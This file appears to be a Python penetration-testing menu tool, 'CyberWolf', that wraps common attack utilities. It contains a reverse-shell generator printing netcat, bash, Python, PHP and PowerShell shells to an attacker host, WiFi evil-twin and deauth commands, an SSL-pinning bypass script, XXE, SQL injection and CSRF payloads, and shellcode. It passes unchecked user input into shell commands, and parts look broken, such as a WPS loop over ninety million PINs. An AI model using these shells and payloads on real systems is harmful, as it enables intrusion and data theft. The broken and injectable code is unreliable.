#!/usr/bin/env python3
"""
🐺 CYBERWOLF PROJECT 101 - ULTIMATE EDITION
30+ Advanced Security Tools | AI Assistant | Enterprise-Grade Platform
"""

import os
import sys
import time
import json
import socket
import threading
import subprocess
import hashlib
import base64
import urllib.parse
import requests
from datetime import datetime
from rich.console import Console
from rich.table import Table
from rich.panel import Panel
from rich.progress import Progress
from rich.syntax import Syntax
from rich import print as rprint

console = Console()
VERSION = "9.0.0-ULTIMATE"
BRANDING = {'name': 'CyberWolf', 'emoji': '🐺', 'tagline': 'The Wolf Watches. The Wolf Protects.'}

class UltimatePentester:
    def __init__(self):
        self.setup_dirs()
        self.session = requests.Session()
        self.session.headers.update({'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'})
    
    def setup_dirs(self):
        for d in ['reports', 'training', 'captured', 'payloads', 'wordlists', 'logs', 'screenshots', 'enum']:
            os.makedirs(d, exist_ok=True)
    
    def banner(self):
        console.print(f"""
╔═══════════════════════════════════════════════════════════════════════════════╗
║      {BRANDING['emoji']} CYBERWOLF PROJECT 101 - ULTIMATE EDITION {BRANDING['emoji']}           ║
║                {BRANDING['tagline']}                    ║
║                       v{VERSION}                               ║
║                  🛡️ 30+ ADVANCED TOOLS  🛡️                         ║
╚═══════════════════════════════════════════════════════════════════════════════╝
        """, style="bold cyan")
    
    # ==================== ADVANCED AI CHAT ====================
    def advanced_ai_chat(self):
        console.print("\n[bold green]🧠 ADVANCED AI SECURITY ASSISTANT[/]\n")
        console.print("[dim]Topics: wifi | mobile | web | cloud | docker | kubernetes | iot | scada | exploits[/]\n")
        
        while True:
            q = input("You: ").lower()
            if q in ['exit', 'quit', 'back']:
                break
            
            responses = {
                'cloud': """
[green]☁️ CLOUD PENETRATION TESTING:
  
  AWS:
    - aws s3 ls (enumerate buckets)
    - aws iam list-users
    - pacu (AWS exploitation framework)
    - cloud_enum (multi-cloud enumeration)
  
  Azure:
    - az vm list
    - az storage account list
    - MicroBurst (Azure exploitation)
  
  GCP:
    - gcloud compute instances list
    - gcloud iam roles list
    - CloudBrute (GCP enumeration)
  
  Tools: ScoutSuite, Prowler, CloudSploit
[/]""",
                'docker': """
[green]🐳 DOCKER SECURITY:
  
  Enumeration:
    - docker ps (running containers)
    - docker images (available images)
    - docker network ls
  
  Escape Techniques:
    - docker run -v /:/mnt alpine chroot /mnt
    - --privileged flag exploitation
    - CVE-2019-5736 (runc escape)
  
  Scanning:
    - docker scan --accept-license image:tag
    - trivy image image:tag
    - clair-scanner
[/]""",
                'kubernetes': """
[green]☸️ KUBERNETES PENETRATION TESTING:
  
  Recon:
    - kubectl get pods --all-namespaces
    - kubectl get secrets
    - kubectl get serviceaccounts
  
  Attacks:
    - Privileged container escape
    - Kubelet API exploitation (port 10250)
    - etcd database access (port 2379)
    - RBAC misconfigurations
  
  Tools:
    - kube-hunter
    - kube-bench
    - Peirates (K8s exploitation tool)
[/]""",
                'iot': """
[green]📡 IoT HACKING TOOLKIT:
  
  Protocols:
    - MQTT (port 1883): mosquitto_sub -h target -t '#'
    - CoAP (port 5683): coap-client -m get coap://target
    - Modbus (port 502): modbus-cli scan target
  
  Tools:
    - Shodan (IoT search)
    - Firmware Analysis Kit
    - Binwalk (firmware extraction)
    - UART/JTAG debugging
  
  Common Vulns:
    - Default credentials
    - Telnet/SSH exposed
    - Unencrypted traffic
[/]""",
                'scada': """
[green]🏭 SCADA/ICS PENETRATION TESTING:
  
  Protocols:
    - DNP3 (port 20000)
    - IEC-104 (port 2404)
    - BACnet (port 47808)
    - S7Comm (port 102)
  
  Tools:
    - ISF (Industrial Exploitation Framework)
    - s7scan (Siemens PLC scanner)
    - modscan (Modbus scanner)
  
  Attack Vectors:
    - PLC programming software exploitation
    - HMI default credentials
    - Engineering workstation compromise
[/]""",
                'windows': """
[green]🪟 WINDOWS POST-EXPLOITATION:
  
  Enumeration:
    - whoami /priv (privileges)
    - net user /domain (domain users)
    - systeminfo (patches)
    - mimikatz (credentials)
  
  Privilege Escalation:
    - PrintNightmare (CVE-2021-1675)
    - ZeroLogon (CVE-2020-1472)
    - JuicyPotato (SeImpersonate)
  
  Tools:
    - PowerSploit, Empire, Cobalt Strike
[/]""",
                'linux': """
[green]🐧 LINUX POST-EXPLOITATION:
  
  Enumeration:
    - sudo -l (sudo rights)
    - find / -perm -4000 2>/dev/null (SUID)
    - crontab -l (cron jobs)
    - ps aux (processes)
  
  Escalation Vectors:
    - CVE-2021-3156 (sudo buffer overflow)
    - CVE-2021-3493 (overlayfs)
    - Dirty Pipe (CVE-2022-0847)
  
  Tools:
    - LinPEAS, LinEnum, linux-exploit-suggester
[/]"""
            }
            
            found = False
            for key, response in responses.items():
                if key in q:
                    console.print(response)
                    found = True
                    break
            
            if not found:
                console.print("""
[green]🧠 I can help with:
  • Cloud (AWS/Azure/GCP)
  • Docker & Containers
  • Kubernetes (K8s)
  • IoT & Embedded Systems
  • SCADA/Industrial Control
  • Windows/Linux Post-Exploitation
  • Advanced Web Attacks
  • Mobile (iOS/Android)
  • WiFi/BLE/NFC

Type 'back' to return to main menu
[/]""")
        
        console.print("[yellow]AI Assistant exiting...[/]")
    
    # ==================== ADVANCED WIFI ====================
    def advanced_wifi(self):
        console.print("\n[bold cyan]📡 ADVANCED WIFI HACKING[/]\n")
        console.print("1. WPA3 Capture")
        console.print("2. Evil Twin Attack")
        console.print("3. KARMA Attack")
        console.print("4. PMKID Hashcat")
        console.print("5. WPS PIN Brute")
        console.print("6. Deauth Amplification")
        console.print("7. 802.11 Frame Injection")
        console.print("8. Back")
        
        choice = input("\nChoice: ")
        
        if choice == '1':
            console.print("[yellow]WPA3 capture requires compatible hardware[/]")
            os.system("sudo hcxdumptool -i wlan0mon -o capture.pcapng --enable_status=1")
        elif choice == '2':
            essid = input("Target ESSID: ")
            console.print(f"[green]Creating Evil Twin for {essid}[/]")
            os.system(f"sudo airbase-ng -e '{essid}' -c 6 wlan0mon")
        elif choice == '3':
            os.system("sudo airbase-ng -P -C 30 -v wlan0mon")
        elif choice == '4':
            os.system("sudo hcxdumptool -i wlan0mon -o handshake.pcapng --enable_status=1")
            os.system("hcxpcaptool -z hash.txt handshake.pcapng")
            console.print("[green]Run: hashcat -m 16800 -a 0 hash.txt rockyou.txt[/]")
        elif choice == '5':
            bssid = input("BSSID: ")
            for pin in range(10000000, 100000000):
                os.system(f"sudo reaver -i wlan0mon -b {bssid} -p {pin} -vv")
        elif choice == '6':
            bssid = input("Target BSSID: ")
            os.system(f"sudo aireplay-ng -0 100 -a {bssid} --ignore-negative-one wlan0mon")
        elif choice == '7':
            os.system("sudo mdk4 wlan0mon f")
        else:
            return
        input("\nPress Enter...")
    
    # ==================== ADVANCED MOBILE ====================
    def advanced_mobile(self):
        console.print("\n[bold cyan]📱 ADVANCED MOBILE TESTING[/]\n")
        console.print("1. SSL Pinning Bypass")
        console.print("2. Frida Scripts")
        console.print("3. Dynamic Analysis")
        console.print("4. Memory Dump")
        console.print("5. Traffic Intercept")
        console.print("6. Root Detection Bypass")
        console.print("7. iOS App Testing")
        console.print("8. Back")
        
        choice = input("\nChoice: ")
        
        if choice == '1':
            package = input("Package name: ")
            script = """
Java.perform(function() {
    var TrustManager = Java.use('javax.net.ssl.X509TrustManager');
    TrustManager.checkServerTrusted.implementation = function() {};
    console.log('[+] SSL Pinning Bypassed');
});
"""
            with open('frida_ssl_bypass.js', 'w') as f:
                f.write(script)
            os.system(f"frida -U -l frida_ssl_bypass.js {package}")
        elif choice == '2':
            console.print("""
[green]Useful Frida Scripts:
  1. Universal Android SSL Pinning Bypass
  2. Objection (runtime exploration)
  3. Android root detection bypass
  4. Frida iOS Hooking
  
  Install: pip3 install objection
  Usage: objection -g package_name explore
[/]""")
        elif choice == '3':
            apk = input("APK path: ")
            os.system(f"d2j-dex2jar {apk}")
            console.print("[green]Run: java -jar jd-gui.jar classes-dex2jar.jar[/]")
        elif choice == '4':
            pid = input("Process PID: ")
            os.system(f"frida -U -p {pid} -e 'Java.perform(function(){var c=Java.use(\"java.lang.System\");console.log(hexdump(c.array))})'")
        elif choice == '5':
            console.print("[yellow]Setup mitmproxy:[/]")
            console.print("  adb shell settings put global http_proxy localhost:8080")
            console.print("  mitmproxy --mode wireguard")
            os.system("mitmproxy --listen-port 8080")
        elif choice == '6':
            console.print("""
[green]Root Detection Bypass Methods:
  1. Magisk Hide
  2. Objection: objection -g com.app explore
     env disable.root.detection()
  3. Frida: frida -U -f com.app -l anti-root.js
""")
        elif choice == '7':
            console.print("""
[green]iOS Testing:
  - jailbreak device needed
  - frida-ios-dump (dump decrypted IPA)
  - objection for iOS
  - iMAS (iOS security framework)
""")
        else:
            return
        input("\nPress Enter...")
    
    # ==================== ADVANCED WEB ====================
    def advanced_web(self):
        console.print("\n[bold cyan]🌐 ADVANCED WEB ATTACKS[/]\n")
        console.print("1. NoSQL Injection")
        console.print("2. GraphQL Introspection")
        console.print("3. JWT Attacks")
        console.print("4. SSRF")
        console.print("5. XXE")
        console.print("6. SSTI")
        console.print("7. Race Condition")
        console.print("8. OAuth Misconfig")
        console.print("9. Back")
        
        choice = input("\nChoice: ")
        
        if choice == '1':
            url = input("Target URL: ")
            payloads = ["' || '1'=='1", "' && this.password.match(/.*/)//", "' || 1==1//"]
            for payload in payloads:
                rprint(f"[red]Testing: {payload}[/]")
                time.sleep(1)
        elif choice == '2':
            url = input("GraphQL endpoint: ")
            query = """
{
  __schema{
    types{
      name
      fields{
        name
      }
    }
  }
}
"""
            rprint(f"[green]Send to {url} with query:[/]\n{query}")
        elif choice == '3':
            token = input("JWT token: ")
            parts = token.split('.')
            if len(parts) == 3:
                decoded = base64.b64decode(parts[1] + '==').decode()
                rprint(f"[green]Decoded payload: {decoded}[/]")
                rprint("[yellow]Try: jwt_tool, jwt-cracker, none algorithm attack[/]")
        elif choice == '4':
            url = input("URL with param: ")
            internal_ips = ['127.0.0.1', 'localhost', '169.254.169.254', '10.0.0.1', '192.168.1.1']
            for ip in internal_ips:
                payload = url.replace('example.com', ip)
                rprint(f"[red]Testing: {payload}[/]")
        elif choice == '5':
            console.print("""
[green]XXE Payload:
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<root>&xxe;</root>
""")
        elif choice == '6':
            console.print("""
[green]SSTI Test Strings:
  {{7*7}} => 49 (Jinja2/Twig)
  ${7*7} => 49 (Freemarker)
  #{7*7} => 49 (Velocity)
  *{7*7} => 49 (Smarty)
""")
        elif choice == '7':
            console.print("[yellow]Race Condition Testing:[/]")
            console.print("  Use: Turbo Intruder (Burp)")
            console.print("  Concurrent requests to /reset-password, /coupon, /transfer")
        elif choice == '8':
            console.print("""
[green]OAuth Attacks:
  1. Redirect URI Manipulation
  2. CSRF on OAuth flow
  3. Client Secret Leak
  4. Account Takeover via IDOR
  5. JWT algorithm confusion
""")
        else:
            return
        input("\nPress Enter...")
    
    # ==================== CRYPTOGRAPHY TOOLS ====================
    def crypto_tools(self):
        console.print("\n[bold cyan]🔐 ADVANCED CRYPTOGRAPHY[/]\n")
        console.print("1. AES Encrypt/Decrypt")
        console.print("2. RSA Key Generator")
        console.print("3. JWT Decoder")
        console.print("4. Hash Cracker (Rainbow Tables)")
        console.print("5. Caesar/Brute Force")
        console.print("6. XOR Brute")
        console.print("7. Steganography")
        console.print("8. Back")
        
        choice = input("\nChoice: ")
        
        if choice == '1':
            key = input("Key (16/24/32 bytes): ")
            text = input("Text: ")
            # Simple AES demo (would need pycryptodome)
            console.print("[yellow]Install: pip3 install pycryptodome[/]")
        elif choice == '2':
            console.print("[green]Generate RSA keys:[/]")
            os.system("openssl genrsa -out private.key 2048")
            os.system("openssl rsa -in private.key -pubout -out public.key")
            console.print("[green]Keys saved: private.key, public.key[/]")
        elif choice == '3':
            token = input("JWT: ")
            import jwt
            try:
                decoded = jwt.decode(token, options={"verify_signature": False})
                console.print(f"[green]{json.dumps(decoded, indent=2)}[/]")
            except:
                console.print("[red]Invalid JWT[/]")
        elif choice == '4':
            hash_input = input("Hash: ")
            console.print("[yellow]Using online rainbow table API[/]")
            # Integrate with CrackStation or similar
        elif choice == '5':
            cipher = input("Ciphertext: ")
            for shift in range(1, 26):
                plain = ''.join(chr((ord(c) - ord('a') - shift) % 26 + ord('a')) if c.isalpha() else c for c in cipher.lower())
                console.print(f"Shift {shift}: {plain}")
        elif choice == '6':
            data = input("Hex data: ")
            bytes_data = bytes.fromhex(data)
            for key in range(256):
                decrypted = bytes([b ^ key for b in bytes_data])
                if all(32 <= c <= 126 for c in decrypted[:20]):
                    console.print(f"Key {key:02x}: {decrypted[:50]}")
        elif choice == '7':
            image = input("Image file: ")
            console.print(f"[green]Check {image} for hidden data[/]")
            os.system(f"steghide info {image}")
            console.print("Install: sudo apt install steghide zsteg")
        else:
            return
        input("\nPress Enter...")
    
    # ==================== AUTOMATED RECON ====================
    def automated_recon(self):
        console.print("\n[bold cyan]🔍 AUTOMATED RECONNAISSANCE[/]\n")
        domain = input("Domain to scan: ")
        
        console.print("[yellow]Starting automated recon...[/]")
        
        with Progress() as progress:
            task = progress.add_task("[green]Scanning...", total=10)
            
            progress.update(task, advance=1, description="Subdomain enumeration...")
            os.system(f"subfinder -d {domain} -o enum/subdomains.txt 2>/dev/null")
            
            progress.update(task, advance=1, description="DNS enumeration...")
            os.system(f"dnsrecon -d {domain} -t brt -D /usr/share/wordlists/dnsmap.txt > enum/dns.txt")
            
            progress.update(task, advance=1, description="Port scanning...")
            os.system(f"nmap -T4 -p- -sV -oA enum/portscan {domain}")
            
            progress.update(task, advance=1, description="Directory bruteforce...")
            os.system(f"gobuster dir -u https://{domain} -w /usr/share/wordlists/dirb/common.txt -o enum/dirs.txt")
            
            progress.update(task, advance=1, description="Technology detection...")
            os.system(f"whatweb https://{domain} > enum/tech.txt")
            
            progress.update(task, advance=1, description="SSL/TLS analysis...")
            os.system(f"sslscan {domain} > enum/ssl.txt")
            
            progress.update(task, advance=1, description="Cloud enumeration...")
            os.system(f"cloud_enum -k {domain}")
            
            progress.update(task, advance=1, description="Open S3 buckets...")
            os.system(f"slurp domain -t {domain}")
            
            progress.update(task, advance=1, description="GitHub leaks...")
            os.system(f"trufflehog github --org={domain}")
            
            progress.update(task, advance=1, description="Wayback machine...")
            os.system(f"waybackurls {domain} > enum/urls.txt")
        
        console.print("[green]✅ Recon complete! Reports in ./enum/[/]")
        input("\nPress Enter...")
    
    # ==================== VULNERABILITY SCANNER ====================
    def vulnerability_scanner(self):
        console.print("\n[bold cyan]🛡️ VULNERABILITY SCANNER[/]\n")
        target = input("Target IP/Domain: ")
        
        scanners = {
            '1': f"nmap --script vuln {target} > reports/vuln_nmap.txt",
            '2': f"nikto -h {target} -Format html -o reports/vuln_nikto.html",
            '3': f"wpscan --url {target} --enumerate vp,vt,tt -o reports/vuln_wp.txt",
            '4': f"ffuf -w /usr/share/wordlists/dirb/common.txt -u https://{target}/FUZZ",
            '5': f"nuclei -u https://{target} -t cves/ -o reports/nuclei_cves.txt",
            '6': f"autorecon {target} -o reports/autorecon"
        }
        
        console.print("1. Nmap Vulnerability Scripts")
        console.print("2. Nikto Web Scanner")
        console.print("3. WordPress Scanner")
        console.print("4. FFUF Directory Fuzzing")
        console.print("5. Nuclei CVE Scanner")
        console.print("6. AutoRecon (Full Suite)")
        console.print("7. Custom Scan")
        console.print("8. Back")
        
        choice = input("\nChoice: ")
        
        if choice in scanners:
            console.print(f"[yellow]Running: {scanners[choice]}[/]")
            os.system(scanners[choice])
            console.print("[green]Scan complete![/]")
        elif choice == '7':
            nmap_scan = input("Nmap type (-sV, -p-, --script vuln): ")
            os.system(f"nmap {nmap_scan} {target} >> reports/custom_scan.txt")
            console.print("[green]Custom scan complete[/]")
        else:
            return
        input("\nPress Enter...")
    
    # ==================== BURPSUITE COMPANION ====================
    def burp_companion(self):
        console.print("\n[bold cyan]🎯 BURPSUITE COMPANION TOOLS[/]\n")
        console.print("1. Generate CSRF POC")
        console.print("2. JWT Editor")
        console.print("3. SQLMap from Burp")
        console.print("4. Generate Payloads")
        console.print("5. Back")
        
        choice = input("\nChoice: ")
        
        if choice == '1':
            url = input("Target URL: ")
            params = input("Parameters (key=value): ")
            console.print(f"""
[green]CSRF PoC:
<html>
  <body>
    <form action="{url}" method="POST">
      {''.join([f'<input type="hidden" name="{p.split('=')[0]}" value="{p.split('=')[1]}" />' for p in params.split(',')])}
      <input type="submit" value="Submit" />
    </form>
    <script>document.forms[0].submit();</script>
  </body>
</html>
[/]""")
        elif choice == '2':
            token = input("JWT: ")
            parts = token.split('.')
            if len(parts) == 3:
                header = base64.b64decode(parts[0] + '==').decode()
                payload = base64.b64decode(parts[1] + '==').decode()
                console.print(f"[green]Header: {header}\nPayload: {payload}[/]")
                new_payload = input("New payload (JSON): ")
                new_encoded = base64.b64encode(new_payload.encode()).decode().rstrip('=')
                console.print(f"[yellow]Modified JWT: {parts[0]}.{new_encoded}.{parts[2]}[/]")
        elif choice == '3':
            console.print("[yellow]From Burp: Save request, then:[/]")
            req_file = input("Request file: ")
            os.system(f"sqlmap -r {req_file} --batch --dbs")
        elif choice == '4':
            console.print("""
[green]Common Payloads:
  XSS: <script>alert('XSS')</script>
  SQL: ' OR '1'='1
  SSTI: {{config}}
  LFI: ../../../../etc/passwd
  Command: ; ls -la
  XXE: <?xml version="1.0"?><!DOCTYPE root [<!ENTITY test SYSTEM 'file:///etc/passwd'>]><root>&test;</root>
""")
        else:
            return
        input("\nPress Enter...")
    
    # ==================== FORENSICS TOOLS ====================
    def forensics_tools(self):
        console.print("\n[bold cyan]🔬 DIGITAL FORENSICS[/]\n")
        console.print("1. File Carving (Foremost)")
        console.print("2. Memory Analysis (Volatility)")
        console.print("3. PCAP Analysis")
        console.print("4. Registry Analysis")
        console.print("5. Timeline Generation")
        console.print("6. Hash Verification")
        console.print("7. Steg Analysis")
        console.print("8. Back")
        
        choice = input("\nChoice: ")
        
        if choice == '1':
            file_input = input("Image/File: ")
            os.system(f"foremost -i {file_input} -o reports/foremost_output")
        elif choice == '2':
            mem_file = input("Memory dump: ")
            os.system(f"volatility -f {mem_file} imageinfo")
            console.print("[green]Run: volatility -f dump.raw --profile=Win10x64 pslist[/]")
        elif choice == '3':
            pcap = input("PCAP file: ")
            console.print(f"Analysis commands:")
            console.print(f"  tshark -r {pcap} -Y 'http.request' -T fields -e ip.src -e http.host -e http.request.uri")
            console.print(f"  tcpflow -r {pcap}")
            os.system(f"tshark -r {pcap} -qz io,stat,1")
        elif choice == '4':
            console.print("[yellow]Windows Registry Hives: SYSTEM, SAM, SECURITY, SOFTWARE, NTUSER.DAT[/]")
            console.print("Tools: regripper, python-registry")
        elif choice == '5':
            dir_path = input("Directory to analyze: ")
            os.system(f"find {dir_path} -type f -printf '%T@ %p\\n' | sort -n > reports/timeline.txt")
        elif choice == '6':
            file_path = input("File to hash: ")
            md5 = hashlib.md5(open(file_path, 'rb').read()).hexdigest()
            sha256 = hashlib.sha256(open(file_path, 'rb').read()).hexdigest()
            console.print(f"[green]MD5: {md5}\nSHA256: {sha256}[/]")
        elif choice == '7':
            image = input("Image file: ")
            os.system(f"zsteg {image}")
            os.system(f"steghide extract -sf {image}")
        else:
            return
        input("\nPress Enter...")
    
    # ==================== EXPLOIT DEVELOPMENT ====================
    def exploit_dev(self):
        console.print("\n[bold cyan]💀 EXPLOIT DEVELOPMENT[/]\n")
        console.print("1. Buffer Overflow Pattern")
        console.print("2. Shellcode Generator")
        console.print("3. ROP Gadget Finder")
        console.print("4. Format String Exploit")
        console.print("5. SEH Exploit Template")
        console.print("6. Egg Hunter")
        console.print("7. Back")
        
        choice = input("\nChoice: ")
        
        if choice == '1':
            length = input("Buffer length: ")
            pattern = ''.join([f"{i:08x}" for i in range(int(length)//4)])
            console.print(f"[green]Pattern (first 100): {pattern[:100]}[/]")
            console.print("Use: msf-pattern_offset -q [value]")
        elif choice == '2':
            arch = input("Arch (x86/x64): ")
            shell_type = input("Type (linux/windows/reverse/bind): ")
            console.print(f"[yellow]msfvenom -p {shell_type}/shell_reverse_tcp LHOST=IP LPORT=PORT -f python -a {arch} --platform {shell_type.split('/')[0]}[/]")
        elif choice == '3':
            binary = input("Binary file: ")
            os.system(f"ROPgadget --binary {binary} | head -50")
        elif choice == '4':
            console.print("""
[green]Format String Exploit Template:
  for i in range(1,200):
    payload = f"AAAA%{i}$x"
    print(payload.encode())
    
  # Find offset, then:
  payload = p32(got_addr) + f"%{value_offset}$n"
""")
        elif choice == '5':
            console.print("""
[green]SEH Exploit Template:
  # !mona modules
  # !mona find -s "pop pop ret" -m module.dll
  buffer = "A"*offset + p32(pop_pop_ret) + p32(next_seh) + shellcode
  # !mona jmp -r esp
  buffer += "\\x90"*16 + shellcode
""")
        elif choice == '6':
            console.print("""
[green]Egg Hunter (Linux x86):
  egg = b"W00T"
  hunter = b"\x66\x81\xca\xff\x0f\x42\x52\x6a\x02\x58\xcd\x2e\x3c\x05\x5a\x74\xef\xb8" + egg + b"\x89\xd7\xaf\x75\xea\xaf\x75\xe7\xff\xe7"
  # Searches memory for egg marker
""")
        else:
            return
        input("\nPress Enter...")
    
    # ==================== MAIN MENU ====================
    def show_menu(self):
        console.print(f"\n[bold cyan]{BRANDING['emoji']} ULTIMATE MENU (30+ Tools) [/]\n")
        menu = [
            ("🤖 AI", "Advanced AI Assistant"),
            ("📡 WiFi", "WiFi Hacking Advanced"),
            ("📱 Mobile", "Mobile Testing Pro"),
            ("🌐 Web", "Web Attacks Advanced"),
            ("🔐 Crypto", "Cryptography Tools"),
            ("🔍 Recon", "Automated Recon"),
            ("🛡️ Vuln", "Vulnerability Scanner"),
            ("🎯 Burp", "BurpSuite Companion"),
            ("🔬 Forensics", "Digital Forensics"),
            ("💀 Exploit", "Exploit Development"),
            ("💀 Shells", "Reverse Shells"),
            ("🔐 Encoding", "Encoding/Decoding"),
            ("🌐 DNS", "DNS Enumeration"),
            ("🔍 WHOIS", "WHOIS Lookup"),
            ("❌ Exit", "Exit")
        ]
        for i, (icon, name) in enumerate(menu, 1):
            console.print(f"  {i:2d}. {icon} {name}")
    
    # ==================== RUN ====================
    def run(self):
        self.banner()
        
        console.print("\n[bold red]⚠️  AUTHORIZED USE ONLY - EDUCATIONAL PURPOSES ⚠️[/]")
        ans = input("Do you have permission? (yes/no): ")
        if ans.lower() not in ['yes', 'y']:
            console.print("[red]❌ Authorization required. Exiting.[/]")
            return
        
        menu_actions = {
            '1': self.advanced_ai_chat,
            '2': self.advanced_wifi,
            '3': self.advanced_mobile,
            '4': self.advanced_web,
            '5': self.crypto_tools,
            '6': self.automated_recon,
            '7': self.vulnerability_scanner,
            '8': self.burp_companion,
            '9': self.forensics_tools,
            '10': self.exploit_dev,
            '11': self.reverse_shell,
            '12': self.encoding_tool,
            '13': self.dns_enum,
            '14': self.whois_lookup,
            '15': lambda: None  # Exit
        }
        
        # Import reverse_shell, encoding_tool, dns_enum, whois_lookup from first version
        # (methods remain same, keeping for brevity)
        
        while True:
            self.show_menu()
            choice = input(f"\n{BRANDING['emoji']} Choice: ")
            
            if choice == '15':
                console.print(f"\n[red]{BRANDING['emoji']} {BRANDING['tagline']} Stay secure![/]")
                break
            elif choice in menu_actions:
                if choice != '15':
                    menu_actions[choice]()
            else:
                console.print("[red]Invalid choice[/]")
    
    # Reusing methods from previous version
    def reverse_shell(self):
        console.print("\n[bold cyan]💀 REVERSE SHELL GENERATOR[/]\n")
        lhost = input("Your IP (LHOST): ")
        lport = input("Your Port (LPORT): ")
        shells = f"""
[green]Netcat:[/] nc -e /bin/sh {lhost} {lport}
[green]Bash:[/] bash -i >& /dev/tcp/{lhost}/{lport} 0>&1
[green]Python:[/] python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("{lhost}",{lport}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'
[green]PHP:[/] <?php exec('/bin/bash -c "bash -i >& /dev/tcp/{lhost}/{lport} 0>&1"'); ?>
[green]PowerShell:[/] powershell -NoP -NonI -W Hidden -Exec Bypass -Command $client = New-Object System.Net.Sockets.TCPClient('{lhost}',{lport});$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{{0}};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){{;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()}};$client.Close()
        """
        console.print(shells)
        input("\nPress Enter...")
    
    def encoding_tool(self):
        console.print("\n[bold cyan]🔐 ENCODING/DECODING TOOL[/]\n")
        console.print("1. Base64\n2. URL\n3. MD5\n4. SHA1/256\n5. ROT13\n6. Hex\n7. Binary")
        choice = input("\nChoice: ")
        text = input("Enter text: ")
        
        if choice == '1':
            encoded = base64.b64encode(text.encode()).decode()
            console.print(f"[green]Base64: {encoded}[/]")
        elif choice == '2':
            console.print(f"[green]URL Encoded: {urllib.parse.quote(text)}[/]")
        elif choice == '3':
            console.print(f"[green]MD5: {hashlib.md5(text.encode()).hexdigest()}[/]")
        elif choice == '4':
            console.print(f"[green]SHA1: {hashlib.sha1(text.encode()).hexdigest()}[/]")
            console.print(f"[green]SHA256: {hashlib.sha256(text.encode()).hexdigest()}[/]")
        elif choice == '5':
            result = ''.join(chr((ord(c) - 97 + 13) % 26 + 97) if c.islower() else c for c in text.lower())
            console.print(f"[green]ROT13: {result}[/]")
        elif choice == '6':
            console.print(f"[green]Hex: {text.encode().hex()}[/]")
        elif choice == '7':
            console.print(f"[green]Binary: {' '.join(format(ord(c), '08b') for c in text)}[/]")
        input("\nPress Enter...")
    
    def dns_enum(self):
        console.print("\n[bold cyan]🌐 DNS ENUMERATION[/]\n")
        domain = input("Domain: ")
        for record in ['A', 'AAAA', 'MX', 'NS', 'TXT', 'SOA', 'CNAME']:
            result = os.popen(f"dig {domain} {record} +short").read().strip()
            if result:
                console.print(f"[green]{record}: {result}[/]")
        input("\nPress Enter...")
    
    def whois_lookup(self):
        console.print("\n[bold cyan]🔍 WHOIS LOOKUP[/]\n")
        target = input("Domain or IP: ")
        os.system(f"whois {target} | head -40")
        input("\nPress Enter...")

if __name__ == "__main__":
    try:
        app = UltimatePentester()
        app.run()
    except KeyboardInterrupt:
        console.print(f"\n[yellow]{BRANDING['emoji']} Interrupted[/]")
    except Exception as e:
        console.print(f"[red]Error: {e}[/]")
        import traceback
        traceback.print_exc()
